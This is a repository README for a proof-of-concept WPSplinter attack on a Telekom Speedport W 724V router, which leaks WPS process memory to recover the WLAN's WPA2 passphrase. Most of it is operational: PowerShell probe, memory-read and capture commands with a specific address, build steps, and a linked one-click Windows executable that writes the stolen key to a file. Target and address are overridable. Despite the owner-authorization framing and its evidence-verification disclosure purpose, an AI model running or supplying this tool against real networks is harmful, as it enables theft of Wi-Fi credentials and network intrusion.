# Speedport W 724V Typ A WPSplinter proof of concept

This repository records a live WPSplinter memory disclosure on an owner-controlled Telekom Speedport W 724V Typ A running firmware `05011603.05.028`. Two separate 512-byte reads from the router's WPS process contained the WLAN's `WPA2-PSK` record and the test passphrase `9647904684063022`. The extracted value exactly matched the key the owner supplied independently. A real 802.11 PCAP of the second successful read is included, along with a PCAP of an earlier unresponsive WPS session.

**Observed outcome:** WPS fragment responses, a calibration memory leak, and recovery of this router's WPA2-PSK. The evidence does not establish code execution or a CVE assignment. The companion Speedport W 723V Typ A was offline and is outside this test.

Previous standalone Windows executable (before the wifit3 update): https://drive.google.com/file/d/1s6-ifgSN8EcdJ0pqwhFF55yvMi3aIWZd/view?usp=drive_link

## Repository contents

| Path | Purpose |
| --- | --- |
| `captures/calibration-state-2795.bin` | Two live WPS response payloads, concatenated in receive order. |
| `captures/wps-context-0044d158-512.bin` | Live 512-byte read from address `0x0044d158`; contains the recovered key. |
| `captures/wps-context-0044d158-recapture-512.bin` | Second live 512-byte read after a router reboot. |
| `captures/w724-wps-live-read-20261204.pcap` | Actual 802.11 monitor capture of the successful second read; one frame contains the exact 512-byte payload above. |
| `captures/w724-wps-no-start-20261204.pcap` | Earlier genuine capture of an unresponsive WPS session; no memory read completed. |
| `evidence/manifest.json` | Target details, capture times, lengths, SHA-256 hashes, and known test key. |
| `evidence/live-session.md` | Chronological observations, commands, and limitations. |
| `tools/verify_evidence.py` | Offline integrity and PSK verification using Python's standard library. |
| `tools/read_memory.py` | Small CLI for a new one-shot WPS memory read. |
| `tools/capture_live_pcap.py` | Record a new WPS session on a second USB adapter as libpcap linktype 105. |
| `tools/portable_experiment.py`, `tools/interactive_menu.py`, `tools/portable_core.py` | Interactive WLAN selection, live status display, evidence verification, and `psk.txt` output. |
| `portable_w724.spec` | Reproducible PyInstaller one-file Windows build. |
| `tests/test_portable_core.py` | Offline tests for changed passphrases, PCAP linkage, and output location. |
| `tools/probe_*.py`, `tools/wifit3_wpsplinter.py` | Wi-Fi discovery, identity, capability, state, calibration, and carrier code. |

The `.bin` files are the actual received payload bytes, not reconstructed examples. The `.pcap` files are actual frames received by the dedicated monitor adapter, not synthesized from the binaries. They intentionally remain tracked by Git. They may contain network credentials; this is a disposable router and the owner explicitly approved their inclusion.

## Verify the published evidence offline

Requires Python 3.11 or newer. No radio or external package is needed:

```powershell
python tools/verify_evidence.py
```

The script checks every included capture against the hashes and sizes in the manifest, reads the calibration fields, locates the `WPA2-PSK` marker in both context reads, and compares the unique 16-digit value at offset 473 to the known test key. This verifies consistency of the provided files; SHA-256 alone does not independently attest to how the radio session was performed.

For each included PCAP, the same script also checks the libpcap header, all record boundaries, the target BSSID, and the EAPOL/EAP frame count. For the successful read, it confirms that one received frame embeds the exact 512 bytes saved separately in the linked `.bin` file.

## Portable one-click Windows executable

`tools/portable_experiment.py` provides a one-click run for this exact router. Build it as the single-file `dist/WPSplinter-W724V.exe`. Double-click it after the router has started and its WLAN is visible. Its English menu scans nearby WLANs, lets you select one, and asks for confirmation before transmitting. The calibrated memory read is enabled only for the listed W 724V BSSID with advertised WPS. Animated terminal status indicators cover the scan, WPS exchange, and evidence check. On success, the recovered PSK is printed in the terminal and written with a final newline to `psk.txt` beside the executable. Each run also writes `runs/<timestamp>/wps-session.pcap`, `wps-context.bin`, `session.log`, and `result.json` beside the executable. No previous or expected PSK is embedded in the program.

The executable bundles Python and [wifit3](https://github.com/derv82/wifit3) at commit `52203a56cd902ac1fe40a65af8168ebfe3a29be5` (the upstream `master` revision used for this build, newer than the v0.7.4 tag). It automatically opens a transmit adapter supporting active monitor mode and a *different* capture adapter on the target channel. If either adapter cannot open, the automatic mode tries other suitable connected adapters; an explicitly selected adapter is not silently replaced. It does not work with every wifit3-listed card: driver capabilities, the operating-system USB binding, and reliable RF transmit and receive still matter. See [wifit3's hardware table](https://github.com/derv82/wifit3/blob/master/docs/SUPPORTED-HARDWARE.md). The parser accepts the router's UTF-8 or Windows-1252 passphrase bytes and writes UTF-8 text to `psk.txt`. It finds one valid WPA2-PSK record even if its offset moves within the returned memory block. A router whose WPS process stopped answering with `WSC_START` may need a restart before another run. If a run fails, an existing `psk.txt` is left untouched and the run's `result.json` records the failure and any successfully opened adapter pair.

**Firmware `05011603.06.003`:** After an intermittent USB access-denied error was isolated to `wlan0`, a direct 768-byte WPS memory read from the same address `0x0044d158` succeeded on the updated router. The returned payload contains one well-formed 50-character PSK record at the same offset as firmware `05011603.05.028`; its exact bytes were verified inside the simultaneous 802.11 PCAP. These newer captures remain local in `dist/diagnostics/` and are not part of the published evidence set. The earlier published `.05.028` captures remain unchanged. The executable does not infer a firmware version or Broadcom chipset from a beacon, and it does not search arbitrary memory addresses if the known profile fails.

From a PowerShell terminal, `WPSplinter-W724V.exe --self-test` opens eligible adapters and reports the accessible automatic pair without WPS transmission. `--menu-preview` runs only the passive scan, selection, and confirmation. `--no-menu` skips selection for scripted use, and `--no-pause` skips the final Enter prompt. `--recover-run <runs/timestamp>` verifies and finishes a previously captured run without transmitting again; it preserves the original `result.json` and writes `recovery.json`. The target BSSID, SSID, channel, read address, and adapter names can be overridden with the corresponding `--help` options. The default 768-byte read covers the full passphrase field, including a 63-byte value.

To reproduce the executable on Windows with Python 3.11+, install the pinned wifit3 checkout and PyInstaller in the same environment, then run from this repository's root:

```powershell
git clone https://github.com/derv82/wifit3.git ..\wifit3
git -C ..\wifit3 checkout 52203a56cd902ac1fe40a65af8168ebfe3a29be5
py -3.11 -m venv .venv
.\.venv\Scripts\python.exe -m pip install -e ..\wifit3 PyInstaller==6.21.0 pytest
.\.venv\Scripts\python.exe -m PyInstaller --clean --noconfirm portable_w724.spec
.\.venv\Scripts\python.exe -m pytest -q tests
```

## Repeat the live probe

These live tools import [wifit3](https://github.com/derv82/wifit3) rather than vendoring its GPL-2.0-only code. The original recorded experiment used commit `b982e6bae544857909b488f6bb7f586a6b9bcb95` on Windows. The updated portable build uses `52203a56cd902ac1fe40a65af8168ebfe3a29be5`. For a fresh checkout, run the following in PowerShell from this repository's root (skip `git clone` if the sibling `wifit3` directory already exists):

```powershell
git clone https://github.com/derv82/wifit3.git ..\wifit3
git -C ..\wifit3 checkout 52203a56cd902ac1fe40a65af8168ebfe3a29be5
py -3.11 -m venv .venv
.\.venv\Scripts\python.exe -m pip install -e ..\wifit3
```

Use `.\.venv\Scripts\python.exe` in place of `python` below. These commands start from this repository's root:

```powershell
python tools/probe_scan.py --ssid WLAN-8YUCCZ --channels 1
python tools/probe_identity.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1
python tools/probe_cap.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1 --declared 0xFFFF
python tools/probe_calibrate.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1 --low-byte 0xc0 --frag-size-value 4193 --leak-frames 2 --hexdump 0 --wait 6
```

After the router has restarted and its WLAN is visible again, the observed one-shot context read can be attempted with:

```powershell
python tools/read_memory.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1 --card wlan0 --address 0x44d158 --length 512 --wait 8
```

This is a firmware and session specific example, not a generic address for every W 724V. WPS may become unresponsive after malformed fragment tests; the recorded successful read followed a router restart. The tools write new files into `captures/`; avoid overwriting the two published evidence files.

To record a new attempt on a separate monitor adapter:

```powershell
python tools/capture_live_pcap.py 58:2a:f7:da:51:83 --ssid WLAN-8YUCCZ --channel 1 --capture-card wlan1 --transmit-card wlan0 --mode leak --address 0x44d158 --length 512 --out captures/new-session.pcap --raw-out captures/new-context.bin
```

The first live PCAP, `w724-wps-no-start-20261204.pcap`, contains 189 genuine target frames (11 EAPOL/EAP). It was recorded after the earlier successful memory read, when the router no longer sent `WSC_START`. It is explicitly an incomplete attempt. After another router reboot, `w724-wps-live-read-20261204.pcap` captured a successful second read: 86 target frames, 10 EAPOL/EAP frames, and the entire 512-byte context in one received frame.

## Interpretation and provenance

The background technique is described in [Quentin Kaiser's Broadcom WPS research](https://qkaiser.github.io/broadcom-wps/). The research page lists the Speedport W 723V and W 724V families but does not assign a CVE to this result. This repository reports the particular firmware and device tested here, with no claim about other releases.

The copied probe modules originated from [WPSplinter-Technicolor-Ubee-PoC](https://github.com/beograd011exe/WPSplinter-Technicolor-Ubee-PoC), commit `1be958bdbb7f082ad834d7a9fccd6a330ad284eb`. Its MIT license and copyright notice are preserved in `LICENSE`. The `read_memory.py` and `verify_evidence.py` wrappers, manifest, and session notes were added for this focused case study. The radio stack is an external dependency, licensed separately.

Use the live commands only on access points you own or are authorized to test.
